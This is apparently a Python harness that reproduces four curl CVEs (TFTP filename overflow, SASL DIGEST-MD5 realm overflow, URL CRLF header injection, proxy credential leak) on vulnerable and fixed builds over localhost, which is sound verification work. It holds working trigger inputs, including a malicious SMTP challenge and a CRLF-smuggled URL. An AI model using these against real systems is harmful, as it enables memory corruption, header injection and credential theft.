"""6件のうち、通信で確かめられる4件を、影響のある版と直した版の両方で動かす。
使い方: python3 -I net.py DIR   （DIR に curl-X と fix-X のビルド済みの木がある）
ネットワークは 127.0.0.1 だけを使う。"""
import base64, os, socket, subprocess, sys, threading

ROOT = os.path.abspath(sys.argv[1])
ENV = {"ASAN_OPTIONS": "detect_leaks=0", "PATH": os.environ["PATH"]}


def serve(handler):
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    s.listen(5)
    seen = []

    def loop():
        while True:
            try:
                c, _ = s.accept()
            except OSError:
                return
            c.settimeout(3)
            try:
                handler(c, seen)
            except (OSError, ValueError):
                pass
            c.close()
    threading.Thread(target=loop, daemon=True).start()
    return s, s.getsockname()[1], seen


def head(c):
    data = b""
    while b"\r\n\r\n" not in data:
        d = c.recv(65536)
        if not d:
            break
        data += d
    return data


def curl(tree, *args):
    p = subprocess.run([f"{ROOT}/{tree}/src/curl", "-sS", "-m", "5", *args],
                       capture_output=True, env=ENV, timeout=60)
    err = p.stderr.decode("latin-1")
    asan = [l for l in err.splitlines() if "ERROR: AddressSanitizer" in l]
    where = [l.strip() for l in err.splitlines() if l.strip().startswith("#") and "/lib/" in l]
    last = err.strip().splitlines()[-1:] or [""]
    return p.returncode, asan[0].split("AddressSanitizer: ")[1].split(" on ")[0] if asan else "", \
        where[:2], "" if asan else last[0]


def tftp(tree):
    u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    u.bind(("127.0.0.1", 0))
    u.settimeout(1)
    r = curl(tree, "-m", "2", f"tftp://127.0.0.1:{u.getsockname()[1]}/" + "A" * 900)
    try:
        n = len(u.recv(65536))
    except OSError:
        n = 0
    return r, f"送られたpacketの長さ {n}"


def sasl(tree):
    chal = 'realm="%s",nonce="abc",qop="auth",algorithm=md5-sess,charset=utf-8' % ("R" * 126)

    def h(c, seen):
        c.sendall(b"220 x ESMTP\r\n")
        while True:
            l = c.recv(4096)
            if not l:
                return
            seen.append(l)
            if l.startswith(b"EHLO"):
                c.sendall(b"250-x\r\n250 AUTH DIGEST-MD5\r\n")
            elif l.startswith(b"AUTH"):
                c.sendall(b"334 " + base64.b64encode(chal.encode()) + b"\r\n")
            else:
                c.sendall(b"535 no\r\n")
    s, port, _ = serve(h)
    # server が選べる realm だけで uri[128] を越える（"smtp/" + 126 文字）
    r = curl(tree, "-u", "u:p", "--mail-from", "a@b", "--mail-rcpt", "c@d",
             "-T", "/dev/null", f"smtp://127.0.0.1:{port}/x")
    s.close()
    return r, ""


def crlf(tree):
    def h(c, seen):
        seen.append(head(c))
        c.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
    s, port, seen = serve(h)
    r = curl(tree, "-g", "-x", f"http://127.0.0.1:{port}",
             "http://example.test/a HTTP/1.1\r\nX-Injected: yes\r\nX-Rest:")
    s.close()
    return r, "proxyに届いた行: " + repr([l for l in b"".join(seen).split(b"\r\n") if b"njected" in l])


def connect401(tree):
    def h(c, seen):
        for _ in range(3):
            q = head(c)
            if not q:
                return
            seen.append(q)
            if len(seen) == 2 and q.startswith(b"CONNECT"):
                c.sendall(b"HTTP/1.1 200 OK\r\n\r\n")
                continue
            c.sendall(b'HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: Basic realm="x"\r\n'
                      b"Content-Length: 0\r\n\r\n")
    s, port, seen = serve(h)
    r = curl(tree, "-p", "--anyauth", "-u", "origin-user:origin-pass",
             "-x", f"http://127.0.0.1:{port}", "http://example.test/")
    s.close()
    auth = [l for l in b"".join(seen).split(b"\r\n") if b"uthorization" in l]
    return r, f"要求の1行目 {[q.split(chr(13).encode())[0] for q in seen]}, proxyに届いた認証の行: {auth}"


for name, v, f in (("CVE-2017-1000100", "7.54.1", tftp), ("CVE-2013-0249", "7.28.0", sasl),
                   ("CVE-2014-8150", "7.39.0", crlf), ("CVE-2026-86414", "8.22.0", connect401)):
    for t in ("curl-", "fix-"):
        (rc, asan, where, last), note = f(t + v)
        print(f"{name}\t{t}{v}\t終了 {rc}\tASan: {asan or 'なし'} {' '.join(where).replace(ROOT, '')}\t{note}\t{last}")
